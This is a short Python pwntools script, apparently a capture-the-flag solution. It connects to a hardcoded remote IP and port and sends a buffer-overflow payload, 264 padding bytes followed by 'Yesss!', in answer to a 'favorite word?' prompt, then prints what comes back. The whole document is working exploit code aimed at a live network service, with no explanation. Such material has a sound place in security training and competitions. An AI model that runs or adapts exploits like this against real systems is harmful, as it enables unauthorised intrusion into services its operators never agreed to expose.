#!/usr/bin/env python3
from pwn import *

context.clear(arch='amd64', os='linux')

HOST = '109.233.56.90'
PORT =  11584   

OFFSET  = 264
TARGET  = b"Yesss!"

payload = b"A" * OFFSET + TARGET

io = remote(HOST, PORT)
io.recvuntil(b"favorite word? ")
io.sendline(payload)
print(io.recvall(timeout=5).decode(errors='replace'))
